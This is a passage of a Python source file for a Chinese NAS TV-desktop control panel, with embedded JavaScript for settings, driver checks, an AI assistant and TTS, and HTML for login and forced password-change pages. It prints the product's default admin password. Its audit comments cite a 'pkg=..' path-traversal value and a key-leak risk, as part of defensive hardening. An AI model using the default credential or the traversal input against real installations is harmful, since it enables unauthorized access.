      done({ok:false,error:(st&&st.error)?st.error:'布局不可用'});
    }).catch(function(e){
      if(settled) return;
      if(tries<MAX){ again(300*tries); return; }
      done({ok:false,error:'布局读取失败：'+((e&&e.message)?e.message:e)});
    });
  }
  attempt();
}
loadLayout();
// 插件列表以前只在「启用/停用/上传插件之后」才拉一次，页面首次加载根本不调它，
// 于是 #plList 里那句静态占位「读取中…」永远是它自己的最后一句——接口明明
// 3 毫秒就回了 {ok:true,plugins:[]}，用户看到的却是一行转不完的字。
loadPlugins();

loadLive();
loadVoice();
loadDisplay();
loadModels();
loadApps();

$('btnSave').onclick=function(){
  // 顶部「保存配置」也把电视首页设置一起存：很多人只会按这个按钮
  try{ tvSave(true); }catch(e){}
  post('/api/config',collect(),function(r){
  msg('msg2',r.ok?('配置已保存。'+(r.changed?' 桌面环境有变化，请点「开始安装 / 补装」。':'')):r.error,r.ok);
  // 存完立刻回读一次：让「已保存账号」那行马上变成新值，而不是等用户自己
  // 刷新页面去猜有没有生效。密码框也顺手清空（值是留空=不修改的语义）。
  if(r.ok){ if($('nasPass')) $('nasPass').value=''; loadConf(); }
  setTimeout(refresh,800);});};
$('btnInstall').onclick=function(){msg('msg2','正在启动安装任务...',true);
  post('/api/install',{},function(r){msg('msg2',r.ok?'安装任务已启动，可在下方日志查看进度':r.error,r.ok);
    setTimeout(refresh,800);});};
$('btnDiag').onclick=function(){
  $('diag').textContent='正在检测...';
  fetch('/api/login-diag',{credentials:'same-origin'}).then(function(r){return r.json();})
    .then(function(r){
      if(r.auth_required){location.href=(window._ftvP||function(u){return u})('/login');return;}
      $('diag').textContent=(r.diag&&r.diag.length)?r.diag.join('\\n'):'未发现异常';
    }).catch(function(){$('diag').textContent='检测失败，请查看面板服务日志';});
  setTimeout(refresh,800);};

// ---- 视频 / 音频驱动 ----
var HWBUSY=false;
function hwBadge(id,ok,txt){var e=$(id);if(!e)return;e.textContent=txt;
  e.className='badge '+(ok?'b-on':'b-off');}
function hwMB(n){return n?(n>1048576?(n/1048576).toFixed(1)+'MB':Math.round(n/1024)+'KB'):'';}
function hwRender(d){
  var v=d.video||{}, a=d.audio||{};
  hwBadge('hwv',!!v.ok,v.ok?'硬解正常':'硬解不可用');
  hwBadge('hwa',!!a.ok,a.ok?'正常':'异常');
  if($('hwtime')) $('hwtime').textContent=d.ts?('检测于 '+(new Date(d.ts*1000)).toLocaleTimeString()+(d.cached?'（缓存）':'')):'';
  var used=null;
  (v.entrypoints||[]).forEach(function(x){if(x.used)used=x;});
  if(!used&&(v.entrypoints||[]).length) used=v.entrypoints[0];
  var drv='—';
  if(used){
    drv=used.name+'（'+hwMB(used.size)+'，入口点 '+
      ((used.entrypoints||[]).map(function(e){return '__vaDriverInit_'+e;}).join('、')||'无')+'）';
    if(used.compatible===false) drv+=' ← 与系统 libva 不兼容';
    else if(used.compatible===true) drv+=' ← 与系统 libva 兼容';
  } else if(v.driver) drv=v.driver.split('/').pop();
  var pk=[];
  Object.keys(v.pkgs||{}).forEach(function(k){pk.push(k+' '+v.pkgs[k]);});
  var tamper=(v.tampered||{})[v.pkg]||[];
  var pkgTxt=(pk.join('；')||'—')+'；文件校验：'+(tamper.length?'被第三方替换':'与系统软件包一致');
  var audioTxt=(a.reason||'—')+((a.modules&&a.modules.length)?('（内核模块：'+a.modules.join('、')+'）'):'');
  var good=(v.backups||[]).filter(function(b){return b.tag==='ok'&&b.files_ok;});
  var bkTxt=good.length?(good.length+' 份，最近 '+good[0].time):'暂无（检测到正常时会自动建立）';
  var gpuTxt=(v.gpus||[]).map(function(g){
    var txt=g.label||g.name||g.card||'未知显卡';
    if(g.connected&&g.connected.length) txt+='（'+g.connected.join('、')+' 已连接）';
    else txt+='（未接显示器）';
    if(g.is_active) txt+=' ← 当前显示';
    return txt;
  }).join('；')||'—';
  var rows=[['显示输出',gpuTxt],['视频硬解',v.reason||'—'],['驱动文件',drv],['驱动包',pkgTxt],
            ['音频驱动',audioTxt],['可用备份',bkTxt]];
  var working=v.working_gpu||{}, active=v.active_gpu||{};
  if(working.label&&active.label&&working.pci!==active.pci){
    rows.splice(1,0,['硬解显卡',working.label+'（回退到可用 GPU；显示仍由 '+active.label+' 输出）']);
  }
  setIfChanged($('hwtbl'),rows.map(function(r){
    return '<tr><td>'+esc(r[0])+'</td><td>'+esc(r[1])+'</td></tr>';}).join(''),false);
  // 失败时把 libva 的原话也贴出来：只说「初始化失败」等于让用户去猜。
  // 注意这里必须用**独立节点** #hwraw，不能和 #hwmsg 抢：hwLoad 里
  // hwRender 之后紧跟 hwAction，而 hwAction 会把「上一次操作结果」写进
  // #hwmsg——同节点的话，每次渲染失败证据都会被那条旧提示覆盖掉。
  var raw=$('hwraw');
  if(raw){
    if(!v.ok&&(v.key_lines||[]).length)
      raw.innerHTML='<div class="warn"><b>libva 原始报错：</b><br>'+
        v.key_lines.map(function(x){return esc(x);}).join('<br>')+'</div>';
    else setIfChanged(raw,'',false);
  }
}
function hwAction(st){
  if(!st) return;
  HWBUSY=!!st.running;
  ['hwFix','hwCheck','hwRoll'].forEach(function(id){var b=$(id);if(b)b.disabled=HWBUSY;});
  if($('hwop')) $('hwop').textContent=HWBUSY?
    ('正在'+(st.action==='install'?'检测并安装驱动':(st.action==='rollback'?'回滚驱动':'重新检测'))+'…'):'';
  if(!HWBUSY&&st.action&&st.msg){
    // 这条是「上一次操作的结果」，和上面的实时检测结论未必同一时刻（比如
    // 手动把驱动改坏之后，徽章已经变红，这条还留着上次修好的字样）。带上
    // 时间戳，它才读得出是历史记录，而不是「现在其实已经修好了」。
    var when=st.ts?('['+(new Date(st.ts*1000)).toLocaleTimeString()+'] '):'';
    msg('hwmsg',when+st.msg,st.ok===true);
  }
}
function hwLoad(force){
  fetch('/api/hw-drivers'+(force?'?force=1':''),{credentials:'same-origin'})
  .then(function(r){return r.json();}).then(function(d){
    if(d.auth_required){location.href=(window._ftvP||function(u){return u})('/login');return;}
    if(d.available===false){msg('hwmsg',d.error||'驱动检测模块未加载',false);return;}
    if(!d.ok){msg('hwmsg',d.error||'检测失败',false);return;}
    hwRender(d.hw||{}); hwAction(d.action||{});
  }).catch(function(){msg('hwmsg','无法读取驱动状态',false);});
}
function hwDo(action,ask){
  if(ask&&!confirm(ask)) return;
  msg('hwmsg','已提交，正在'+(action==='install'?'检测并安装驱动':(action==='rollback'?'回滚驱动':'重新检测'))+'…',true);
  post('/api/hw-drivers',{action:action,confirm:true},function(r){
    if(!r.ok){msg('hwmsg',r.error||'操作被拒绝',false);return;}
    setTimeout(function(){hwLoad(true);},1500);
  });
}
if($('hwCheck')) $('hwCheck').onclick=function(){hwLoad(true);};
if($('hwFix')) $('hwFix').onclick=function(){hwDo('install');};
if($('hwRoll')) $('hwRoll').onclick=function(){
  hwDo('rollback','回滚会用本地备份的驱动覆盖当前驱动文件（/usr/lib/.../dri 下）。确定继续？');};
hwLoad(true);
setInterval(function(){hwLoad(false);},6000);

// ---- AI 助手（外部 OpenAI 兼容接口）
var AIBUSY=false, AIHIST=[];
function aiPaint(){
  var box=$('aiLog'); if(!box) return;
  if(!AIHIST.length){
    box.innerHTML='<span class="hint">还没有对话。下面输入问题，或从电视上用语音提问。</span>';
    return;
  }
  var h='';
  AIHIST.forEach(function(it){
    h+='<div class="q">'+esc(it.q)+'</div>';
    h+= it.a ? ('<div class="a">'+esc(it.a)+'</div>')
             : '<div class="a hint">思考中…</div>';
    if(it.meta) h+='<div class="meta">'+esc(it.meta)+'</div>';
  });
  box.innerHTML=h;
  box.scrollTop=box.scrollHeight;
}
function aiFill(d){
  if(!d) return;
  if(d.auth_required){location.href=(window._ftvP||function(u){return u})('/login');return;}
  var b=$('aiSt'), note=$('aiNote');
  if(b){
    if(d.enabled===false){
      b.className='badge b-off'; b.textContent='已关闭';
      if(note) note.textContent='面板里关掉了，电视提问会直接说已关闭；桌面插件不受影响';
      if($('aiSend')) $('aiSend').disabled=true;
      return;
    }
    if(d.configured){
      b.className='badge b-on'; b.textContent='就绪';
      if(note) note.textContent=(d.model||'—')+(d.base?(' · '+d.base):'');
      if($('aiSend')) $('aiSend').disabled=false;
    }else{
      b.className='badge b-off'; b.textContent='未配置';
      if(note) note.textContent=d.error||'填好接口地址和模型就能用';
      if($('aiSend')) $('aiSend').disabled=true;
    }
  }
  // 只在输入框还空着时回填，别把用户正在改的内容冲掉
  if($('aiBase') && !$('aiBase').value) $('aiBase').value=d.base||'';
  if($('aiModel') && !$('aiModel').value) $('aiModel').value=d.model||'';
  if($('aiPrompt') && !$('aiPrompt').value) $('aiPrompt').value=d.prompt||'';
  if($('aiEnabled')) $('aiEnabled').value=d.enabled===false?'0':'1';
  if($('aiSearchMode')) $('aiSearchMode').value=d.search_mode||'server';
  if($('aiReasoning')) $('aiReasoning').value=d.reasoning||'low';
  if($('aiSearchEngine') && d.search_engine) $('aiSearchEngine').value=d.search_engine;
  if($('aiSearchBase') && !$('aiSearchBase').value) $('aiSearchBase').value=d.search_base||'';
  if($('aiCity') && !$('aiCity').value) $('aiCity').value=d.weather_city||'';
  if($('aiSearchKeyHint')) $('aiSearchKeyHint').textContent=d.has_search_key
    ? ('已保存 '+d.search_key+'（留空不改）') : '没填就用免 key 的 360 搜索';
  if($('aiKeyHint')) $('aiKeyHint').textContent=d.has_key
    ? ('已保存 '+d.key+'（留空不改）') : '尚未保存密钥（本地模型可留空）';
  if($('aiSend') && !d.configured) $('aiSend').disabled=true;
}
function aiLoad(){
  fetch('/api/ai/status',{credentials:'same-origin'}).then(function(r){return r.json();})
  .then(aiFill)
  .catch(function(){
    var b=$('aiSt');
    if(b){ b.className='badge b-off'; b.textContent='读取失败'; }
  });
}
var AIMODELS=[];
function aiFilterModels(){
  var sel=$('aiModelSel'); if(!sel) return;
  var f=$('aiModelFilter');
  var kw=(f?f.value:'').trim().toLowerCase();
  var cur=($('aiModel')?$('aiModel').value:'');
  var items=AIMODELS.filter(function(x){return !kw||x.toLowerCase().indexOf(kw)>=0;});
  sel.innerHTML=items.map(function(x){
    return '<option'+(x===cur?' selected':'')+'>'+esc(x)+'</option>';}).join('');
  if($('aiModelCount'))
    $('aiModelCount').textContent=items.length+' / '+AIMODELS.length+' 个';
}
function aiProbeList(fill){
  var base=($('aiBase')?$('aiBase').value:'').trim();
  var key=($('aiKey')?$('aiKey').value:'').trim();
  msg('aiProbeMsg', fill?'获取模型中（首次拉列表可能几秒）…':'正在连接…', true);
  post('/api/ai/probe',{base:base,key:key,cache:fill?1:0},function(r){
    if(!r||r.ok===false){ msg('aiProbeMsg',(r&&r.error)||'连接失败',false); return; }
    var ms=r.models||[];
    msg('aiProbeMsg','连接成功：'+(r.ms!=null?(r.ms+' ms，'):'')+ms.length+' 个模型',true);
    if(fill){
      AIMODELS=ms.slice();
      if($('aiModelRow')) $('aiModelRow').style.display=ms.length?'':'none';
      aiFilterModels();
    }
  });
}
function aiSave(){
  var body={
    base:($('aiBase')?$('aiBase').value:''),
    key:($('aiKey')?$('aiKey').value:''),
    model:($('aiModel')?$('aiModel').value:''),
    prompt:($('aiPrompt')?$('aiPrompt').value:''),
    enabled:($('aiEnabled')?$('aiEnabled').value:'1'),
    search_mode:($('aiSearchMode')?$('aiSearchMode').value:'server'),
    search:(($('aiSearchMode')?$('aiSearchMode').value:'server')==='off'?'0':'1'),
    search_engine:($('aiSearchEngine')?$('aiSearchEngine').value:'auto'),
    search_key:($('aiSearchKey')?$('aiSearchKey').value:''),
    search_base:($('aiSearchBase')?$('aiSearchBase').value:''),
    weather_city:($('aiCity')?$('aiCity').value:''),
    reasoning:($('aiReasoning')?$('aiReasoning').value:'low')
  };
  msg('aiSaveMsg','保存中…',true);
  post('/api/ai/config',body,function(r){
    if(!r||r.ok===false){ msg('aiSaveMsg',(r&&r.error)||'保存失败',false); return; }
    msg('aiSaveMsg','已保存',true);
    if($('aiKey')) $('aiKey').value='';
    if($('aiSearchKey')) $('aiSearchKey').value='';
    aiFill(r.status||{});
    aiLoad();
  });
}
function aiSend(){
  if(AIBUSY) return;
  var inp=$('aiQ'), q=(inp?inp.value:'').trim();
  if(!q) return;
  var item={q:q,a:''};
  AIHIST.push(item); aiPaint();
  if(inp) inp.value='';
  AIBUSY=true;
  if($('aiSend')) $('aiSend').disabled=true;
  msg('aiMsg','已提交，等接口返回…',true);
  var t0=Date.now();
  var hist=AIHIST.slice(0,-1).map(function(x){return {q:x.q,a:x.a};});
  post('/api/ai/chat',{q:q,history:hist},function(r){
    AIBUSY=false;
    if($('aiSend')) $('aiSend').disabled=false;
    if(!r||r.ok===false){
      AIHIST.pop(); aiPaint();
      msg('aiMsg',(r&&r.error)||'请求失败',false);
      return;
    }
    item.a=r.answer||'';
    var m=r.meta||{};
    item.meta=((Date.now()-t0)/1000).toFixed(1)+' 秒'+(m.chars?('，'+m.chars+' 字'):'');
    aiPaint();
    msg('aiMsg','完成',true);
  });
}
if($('aiSave')) $('aiSave').onclick=aiSave;
if($('aiProbe')) $('aiProbe').onclick=function(){aiProbeList(false);};
if($('aiModels')) $('aiModels').onclick=function(){aiProbeList(true);};
if($('aiModelSel')) $('aiModelSel').onchange=function(){
  if($('aiModel')) $('aiModel').value=this.value;};
if($('aiSend')) $('aiSend').onclick=aiSend;
if($('aiClear')) $('aiClear').onclick=function(){
  AIHIST=[]; aiPaint(); msg('aiMsg','已清空',true);};
aiLoad();

// ---------------- 回答语音（播音腔音色） ----------------
function ttFill(d){
  if(!d) return;
  var b=$('ttSt'), note=$('ttNote');
  if(b){
    if(d.available && d.engine){
      b.className='badge b-on';
      b.textContent = d.engine==='edge-tts' ? '播音腔'
                    : (d.engine==='espeak-ng' ? '机械音' : (d.engine||'未知'));
      if(note) note.textContent = d.engine==='edge-tts'
        ? ('微软神经语音 · ' + (d.voice||''))
        : (d.available ? '克隆/机械音（断网时的兜底）' : '模块未加载');
    }else{
      b.className='badge b-off'; b.textContent='不可用';
      if(note) note.textContent=d.error||'';
    }
  }
  var sel=$('ttVoice');
  if(sel && d.voices && d.voices.length){
    var cur=d.voice||'';
    var h='';
    d.voices.forEach(function(v){
      h+='<option value="'+esc(v.id)+'"'+(v.id===cur?' selected':'')+'>'+esc(v.label)+'</option>';
    });
    sel.innerHTML=h;
  }
}
function ttLoad(){
  fetch('/api/tts/status',{credentials:'same-origin'}).then(function(r){return r.json();})
  .then(ttFill)
  .catch(function(){
    var b=$('ttSt');
    if(b){ b.className='badge b-off'; b.textContent='读取失败'; }
  });
}
if($('ttSave')) $('ttSave').onclick=function(){
  var sel=$('ttVoice'); if(!sel) return;
  msg('ttMsg','保存中…',null);
  post('/api/tts/config',{voice:sel.value},function(r){
    if(r && r.ok){ msg('ttMsg','已保存：'+sel.options[sel.selectedIndex].text,true); ttFill(r.status); }
    else msg('ttMsg','保存失败：'+((r&&r.error)||'未知原因'),false);
  });
};
if($('ttTest')) $('ttTest').onclick=function(){
  msg('ttMsg','让电视念一句…',null);
  post('/api/tts/test',{},function(r){
    if(r && r.ok) msg('ttMsg','已经让电视开口了，注意听',true);
    else msg('ttMsg','试听失败：'+((r&&r.error)||'未知原因'),false);
  });
};
ttLoad();

// ---------------- 分类标签 ----------------
function showTab(name){
  var cs=document.querySelectorAll('.card[data-tab]');
  for(var i=0;i<cs.length;i++){
    var t=cs[i].getAttribute('data-tab');
    cs[i].style.display=(t===name)?'block':'none';
  }
  var bs=document.querySelectorAll('.tabs .tab');
  for(var k=0;k<bs.length;k++){
    bs[k].className='tab'+(bs[k].getAttribute('data-tab')===name?' on':'');
  }
  try{localStorage.setItem('fnTvTab',name);}catch(e){}
}
(function(){
  var bs=document.querySelectorAll('.tabs .tab');
  for(var i=0;i<bs.length;i++){
    (function(b){b.onclick=function(){showTab(b.getAttribute('data-tab'));};})(bs[i]);
  }
  var last='basic';
  try{last=localStorage.getItem('fnTvTab')||'basic';}catch(e){}
  showTab(last);
})();

// ---------------- 影视TV 设置 ----------------
function tvMsg(text, ok){
  var el=$('tvMsg');
  if(!el) return;
  el.textContent=text||'';
  el.className=ok?'ok':'er';
}
function loadMediaTv(){
  fetch('/api/mediatv',{credentials:'same-origin'}).then(function(r){return r.json();})
    .then(function(d){
      if(!d||d.ok===false) return;
      if($('tvServer')) $('tvServer').value=d.server||'';
      if($('tvUser')) $('tvUser').value=d.username||'';
      if($('tvDecode')) $('tvDecode').value=d.decode_mode||'auto';
      if($('tvQuality')) $('tvQuality').value=d.quality||'auto';
      if($('tvAspect')) $('tvAspect').value=d.aspect||'default';
      if($('tvChan')) $('tvChan').value=d.audio_channels||'auto';
      if($('tvImage')) $('tvImage').value=d.image_mode||'auto';
      if($('tvSpdif')) $('tvSpdif').value=d.audio_spdif?'1':'0';
      if($('tvNext')) $('tvNext').value=d.auto_next?'1':'0';
      if($('tvInfo')) $('tvInfo').value=d.show_play_info?'1':'0';
      if($('tvSubLang')) $('tvSubLang').value=d.subtitle_language||'';
      if($('tvAudLang')) $('tvAudLang').value=d.audio_language||'';
      if($('tvPass')){ $('tvPass').value='';
        $('tvPass').placeholder=d.has_password?'已保存，留空不修改':'留空 = 不修改'; }
      var st=$('tvState');
      if(st){
        if(d.has_token){ st.textContent='已登录'; st.className='badge b-on'; }
        else { st.textContent=d.has_password?'有账号未登录':'未配置'; st.className='badge b-off'; }
      }
      if($('tvWho')) $('tvWho').textContent=(d.username?('账号 '+d.username+' · '):'')+
        (d.server?('服务器 '+d.server):'还没填服务器');
      if($('tvPath')) $('tvPath').textContent=d.path||'（还没生成）';
    }).catch(function(){});
}
if($('pairOpen')){
  $('pairOpen').onclick=function(){
    post('/api/remote/pair', {seconds:120}, function(r){
      if(!r||r.ok===false){ msg('pairMsg',(r&&r.error)||'打开失败',false); return; }
      msg('pairMsg','已打开，2 分钟内可以在手机上重新扫码/扫描设备',true);
      loadPair();
    });
  };
}
function loadPair(){
  fetch('/api/remote/ping',{credentials:'same-origin'}).then(function(r){return r.json();})
    .then(function(r){
      var st=$('pairState'); if(!st) return;
      if(r&&r.pair_left>0){ st.textContent='配对窗口开放中，还剩 '+r.pair_left+' 秒'; }
      else { st.textContent='配对窗口已关闭（已配对的手机不受影响）'; }
    }).catch(function(){});
}
loadPair();
if($('tvSave')){
  $('tvSave').onclick=function(){
    var body={server:($('tvServer').value||'').trim(), username:($('tvUser').value||'').trim(),
      password:($('tvPass').value||''),
      decode_mode:$('tvDecode').value, quality:$('tvQuality').value,
      aspect:$('tvAspect').value, audio_channels:$('tvChan').value,
      image_mode:$('tvImage').value, audio_spdif:$('tvSpdif').value,
      auto_next:$('tvNext').value, show_play_info:$('tvInfo').value,
      subtitle_language:($('tvSubLang').value||'').trim(),
      audio_language:($('tvAudLang').value||'').trim()};
    tvMsg('正在保存…', true);
    post('/api/mediatv/save', body, function(r){
      if(!r||r.ok===false){ tvMsg((r&&r.error)||'保存失败', false); return; }
      tvMsg('已保存。到电视上重开一次「影视TV」生效；改了账号/服务器记得点「测试并登录」。', true);
      loadMediaTv();
    });
  };
}
if($('tvLogout')){
  $('tvLogout').onclick=function(){
    if(!confirm('退出登录会清掉电视端保存的 token，电视上要重新登录。继续？')) return;
    tvMsg('正在退出…', true);
    post('/api/mediatv/logout', {}, function(r){
      if(!r||r.ok===false){ tvMsg((r&&r.error)||'退出失败', false); return; }
      tvMsg('已退出登录。', true);
      loadMediaTv();
    });
  };
}
if($('tvLogin')){
  $('tvLogin').onclick=function(){
    var body={server:($('tvServer').value||'').trim(), username:($('tvUser').value||'').trim(),
      password:($('tvPass').value||'')};
    tvMsg('正在登录…', true);
    post('/api/mediatv/login', body, function(r){
      if(!r||r.ok===false){ tvMsg((r&&r.error)||'登录失败', false); return; }
      tvMsg('登录成功，token 已写入电视配置。到电视上重开一次「影视TV」即可。', true);
      loadMediaTv();
    });
  };
}
loadMediaTv();

loadConf();refresh();setInterval(refresh,2000);
</script><script>
/* 「首页布局」兜底：主脚本只要有一行在 loadLayout() 之前抛错，lyGrid 就会
   永远停在静态占位「读取中…」，用户什么也看不到（真机反馈过）。这段独立
   执行，9 秒后没渲染出内容就换成可操作提示。 */
setTimeout(function(){
  var b=document.getElementById('lyGrid');
  if(!b||b.getAttribute('data-rendered')==='1') return;
  b.innerHTML='<div class="hint" style="padding:12px">布局没加载出来：'
    +'页面脚本可能报错了。刷新一次；仍不行就按 F12 看 Console 第一行红字，'
    +'把那条发我。</div>';
},9000);
</script>
</body></html>"""

# 空密码 + 非内网来源时的落地页。这里不能给登录表单：面板根本没有密码可对，
# 表单提交也只会跳回本页，用户会卡在死循环里，所以直接说清原因和两条出路。


LOGIN_PAGE = """<!DOCTYPE html><html lang="zh-CN"><head><meta charset="utf-8">
<title>飞牛TV桌面 - 访问验证</title><style>
body{margin:0;height:100vh;display:flex;align-items:center;justify-content:center;
 background:#f5f6f8;font:14px/1.6 sans-serif}
.box{background:#fff;border:1px solid #e3e5e8;border-radius:8px;padding:26px;width:320px}
h1{font-size:17px;margin:0 0 16px}
label{display:block;color:#666;font-size:12px;margin:0 0 4px}
input{width:100%;box-sizing:border-box;padding:8px;border:1px solid #ccc;border-radius:4px;margin-bottom:12px}
button{width:100%;padding:9px;border:0;border-radius:4px;background:#2b7de9;color:#fff;cursor:pointer}
p{color:#888;font-size:12px;margin:10px 0 0}
</style></head><body><form class="box" method="post" action="/login">
<h1>登录「飞牛TV桌面」面板</h1>
<label>账号</label><input type="text" name="u" value="__USER__" autocomplete="username" autofocus>
<label>密码</label><input type="password" name="p" placeholder="面板密码" autocomplete="current-password">
<button type="submit">进入</button>
<p id="e" style="color:#d9534f">__ERROR__</p>
<p>首次安装默认账号 <code>admin</code>、密码 <code>123456789</code>，登录后必须改掉默认密码。</p>
</form></body></html>"""


# 首登强制改密页。刻意做成「除改密外没有任何出口」：没有跳过按钮、没有导航、
# 浏览器后退也只会回到登录页（改密前 / 一律返回这一页）。后端还有一道守卫，
# 未改密时所有 /api/* 与主界面都 403，改这一页的 DOM 也绕不过去。
FORCE_PWD_PAGE = """<!DOCTYPE html><html lang="zh-CN"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>飞牛TV桌面 - 必须先修改默认密码</title><style>
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;
 background:#f5f6f8;font:14px/1.6 sans-serif}
.box{background:#fff;border:1px solid #e3e5e8;border-radius:8px;padding:26px;width:360px}
h1{font-size:17px;margin:0 0 8px}
.tip{color:#8a6d3b;background:#fcf8e3;border:1px solid #faebcc;border-radius:4px;
 padding:8px 10px;font-size:12px;margin:0 0 16px}
label{display:block;color:#666;font-size:12px;margin:0 0 4px}
input{width:100%;box-sizing:border-box;padding:8px;border:1px solid #ccc;border-radius:4px;margin-bottom:12px}
button{width:100%;padding:9px;border:0;border-radius:4px;background:#2b7de9;color:#fff;cursor:pointer}
button[disabled]{background:#9bbef0}
p.msg{font-size:12px;margin:10px 0 0;color:#d9534f;min-height:18px}
</style></head><body><form class="box" id="f">
<h1>请先修改默认密码</h1>
<div class="tip">面板当前用的是安装时的默认密码（<code>123456789</code>）。
为了避免把它带到公网上，改密之前面板只开放这一个页面。</div>
<label>当前密码</label><input type="password" id="old" autocomplete="current-password" value="">
<label>新密码（至少 8 位，不能是默认密码）</label><input type="password" id="new" autocomplete="new-password">
<label>确认新密码</label><input type="password" id="new2" autocomplete="new-password">
<button type="submit" id="b">保存并进入面板</button>
<p class="msg" id="m"></p>
</form><script>
(function(){
  var PFX="__PFX__";
  var m=document.getElementById('m'),b=document.getElementById('b');
  document.getElementById('f').addEventListener('submit',function(ev){
    ev.preventDefault();
    var o=document.getElementById('old').value,
        n=document.getElementById('new').value,
        n2=document.getElementById('new2').value;
    if(!o){m.textContent='请输入当前密码';return;}
    if(n.length<8){m.textContent='新密码至少 8 位';return;}
    if(n==='123456789'){m.textContent='新密码不能还是默认密码';return;}
    if(n!==n2){m.textContent='两次输入的新密码不一致';return;}
    b.disabled=true;m.style.color='#888';m.textContent='正在保存…';
    fetch(PFX+'/api/panel/change-password',{method:'POST',
      credentials:'same-origin',headers:{'Content-Type':'application/json'},
      body:JSON.stringify({old:o,new:n})})
    .then(function(r){return r.json();})
    .then(function(d){
      if(d&&d.ok){m.style.color='#3c763d';m.textContent='已保存，正在进入面板…';
        location.href=PFX+'/';return;}
      b.disabled=false;m.style.color='#d9534f';
      m.textContent=(d&&d.error)||'保存失败';
    })
    .catch(function(e){b.disabled=false;m.style.color='#d9534f';
      m.textContent='网络错误：'+e;});
  });
})();
</script></body></html>"""


def _render_page(page, pfx=None):
    """把整页里的 __PFX__ / action="/login" 换成「本次请求」的挂载前缀。

    走统一网关时页面在 /app/fnos-desktop/ 下，写死站根路径的 POST/跳转会
    打到站根（网关回 405）。局域直接连时前缀为空，行为不变。
    """
    pfx = _path_prefix() if pfx is None else pfx
    if pfx:
        page = page.replace("__PFX__", pfx)
        page = page.replace('action="/login"', 'action="%s/login"' % pfx)
    else:
        page = page.replace("__PFX__", "")
    return page


def _login_html(error="", pfx=None, user=None):
    """渲染登录页，表单 action 跟着「本次请求」的挂载前缀走。

    走统一网关时页面在 /app/fnos-desktop/ 下，action 若写死 "/login"，
    POST 会打到站根 —— 网关对站根的 POST 回 405（这就是「设了密码就变
    405 白页」的直接原因）。前缀取当前请求的（panel 进程同时还活着
    18620 直连那条路，不能拿环境变量一刀切），局域网直连时为空、
    表单仍是 /login。
    """
    page = LOGIN_PAGE.replace("__ERROR__", error)
    page = page.replace("__USER__", _htmllib.escape(user or DEFAULT_PANEL_USER))
    return _render_page(page, pfx)


def _force_pwd_html(pfx=None):
    """首登强制改密页（带挂载前缀）。"""
    return _render_page(FORCE_PWD_PAGE, pfx)


# 只放行「本机自己人」的接口前缀：/api/ai/* 是电视语音问 AI，/api/app-start 是
# 电视端请面板去应用中心启动上游应用（光鸭云盘磁贴），/api/tv-voice 是应用安装
# 时用 fnos-tv-voice-register 登记自己的语音能力。三个条件同时成立才放行：
# 对端回环、Host 回环、无 X-Forwarded-*（见 _local_api_ok）。
# ---- AI 调用配额（审计 FNTV-18，2026-12-11）
# 一次提问在服务端可能自己搜两轮网页、prompt 上万 token；电视上没有「这次花了
# 多少」的反馈，插件又随时能打这条口子。给一个分钟窗口 + 日额度：超了回 429，
# 前端照常显示错误，不会静默扣钱。日计数落盘，面板重启不清零。
AI_MIN_LIMIT = int(os.environ.get("FNOS_TV_AI_MIN_LIMIT") or 6)
AI_DAY_LIMIT = int(os.environ.get("FNOS_TV_AI_DAY_LIMIT") or 200)
AI_QUOTA_PATH = os.path.join(PKGVAR, "ai_quota.json")
_AI_HITS = []
_AI_DAY = {"day": "", "n": 0}
_AI_LOCK = threading.Lock()


def _ai_quota_load():
    try:
        with open(AI_QUOTA_PATH, "r", encoding="utf-8") as fh:
            d = json.load(fh)
        if isinstance(d, dict):
            _AI_DAY["day"] = str(d.get("day") or "")
            _AI_DAY["n"] = int(d.get("n") or 0)
    except (OSError, ValueError, TypeError):
        pass


def _ai_quota_save():
    try:
        os.makedirs(PKGVAR, exist_ok=True)
        tmp = AI_QUOTA_PATH + ".tmp"
        with open(tmp, "w", encoding="utf-8") as fh:
            json.dump(_AI_DAY, fh)
        os.replace(tmp, AI_QUOTA_PATH)
    except OSError:
        pass


def ai_quota_take():
    """记一次调用。返回 (ok, reason)。"""
    now = time.time()
    day = time.strftime("%Y-%m-%d", time.localtime(now))
    with _AI_LOCK:
        _ai_quota_load()
        if _AI_DAY.get("day") != day:
            _AI_DAY["day"] = day
            _AI_DAY["n"] = 0
        _AI_HITS[:] = [t for t in _AI_HITS if now - t < 60]
        if len(_AI_HITS) >= AI_MIN_LIMIT:
            return False, "问得太快了：每分钟最多 %d 次，稍等一下" % AI_MIN_LIMIT
        if _AI_DAY["n"] >= AI_DAY_LIMIT:
            return False, "今天的 AI 调用到了上限（%d 次）" % AI_DAY_LIMIT
        _AI_HITS.append(now)
        _AI_DAY["n"] += 1
        _ai_quota_save()
        return True, ""


LOCAL_API_PREFIX = "/api/ai/"
LOCAL_APP_PREFIX = "/api/app-start"
LOCAL_VOICE_PREFIX = "/api/tv-voice"
# 审计 FNTV-01（2026-12-10）：这些接口要么握着密钥（AI 上游/Key、NAS 账号），
# 要么能以 root 装包/起应用。空密码时**只认本机这一跳**，不跟着「同网段免密」
# 一起放宽——否则局域网内任何人改一下 base 就能让面板把已存的 Key 送出去。
SECRET_PATHS = frozenset((
    "/api/ai/config",          # 改 AI 上游 base/key
    "/api/tts/config",         # 改 TTS 音色（同一类"改配置就变味"的写）
    "/api/app-start",          # 以 root 启动任意已装包
    "/api/install",            # 以 root 装 fpk
    "/api/mediatv/login",      # 写 NAS 账号口令
    "/api/mediatv/save",       # 写影视服务器地址/凭据
    "/api/tv-plugins/upload",  # 审计 FNTV-15：上传即安装插件，等于让桌面
                               # 执行任意 Python，和"装 fpk"同一档
))
# 只对写入生效的敏感路径：GET /api/tv-plugins 是列表（面板页面自己要用），
# POST 同一条路是装/卸/开关插件——后者和 upload 一样能让桌面跑任意代码。
SECRET_POST_PATHS = frozenset((
    "/api/tv-plugins",
))
# 应用中心自己的包名规则（小写字母数字 + . _ -）。审计 FNTV-07：
# 以前只禁 "/"，"pkg=.." 能过 isdir("/var/apps/..") 那一关。
APP_PKG_RE = re.compile(r"^[a-z0-9][a-z0-9._-]{0,63}$")

# 「默认密码未改」状态下仅这两条路可用：改密页与改密接口。其余一切（主界面、
# 状态、配置、装包、启应用）都不放行——这是「首装强制改密、不可绕过」的闸。
MUST_CHANGE_PATHS = frozenset((
    "/set-password",
    "/api/panel/change-password",
))


class Handler(BaseHTTPRequestHandler):
    server_version = "fnos-desktop/" + _detect_version()
